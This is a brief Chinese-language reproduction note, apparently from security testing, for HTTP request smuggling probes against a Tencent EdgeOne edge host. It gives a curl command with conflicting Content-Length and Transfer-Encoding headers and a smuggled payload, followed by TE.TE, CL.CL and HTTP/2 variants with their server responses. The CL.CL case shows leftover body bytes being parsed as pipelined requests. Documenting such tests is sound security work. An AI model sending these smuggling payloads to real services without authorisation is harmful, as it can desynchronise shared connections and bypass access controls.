复现：
1) curl -sS -k --noproxy '*' --http1.1 -A "$UA" -H "Content-Length: 6" -H "Transfer-Encoding: chunked" --data-binary $'0\r\n\r\nG' -D - "https://<edgeone-host>/x.js"
   → HTTP/1.1 400 / Server: TencentEdgeOne / Content-Length: 27 / Connection: close / body: bad request, http smuggling
2) TE.TE: Transfer-Encoding: chunked + Transfer-Encoding: x → 400 Server: Lego Server, body "invalid header:" + base64(整个请求)
3) CL.CL: Content-Length: <full> + Content-Length: 4 → 终止跳按最后 CL 把 body 剩余解析成流水线请求，逐条走白名单（无后缀→边缘404）与鉴权（/agentApi/system/*→401）
4) HTTP/2: content-length + transfer-encoding → RST_STREAM INTERNAL_ERROR(2)；头值含 CRLF → GOAWAY PROTOCOL_ERROR(1)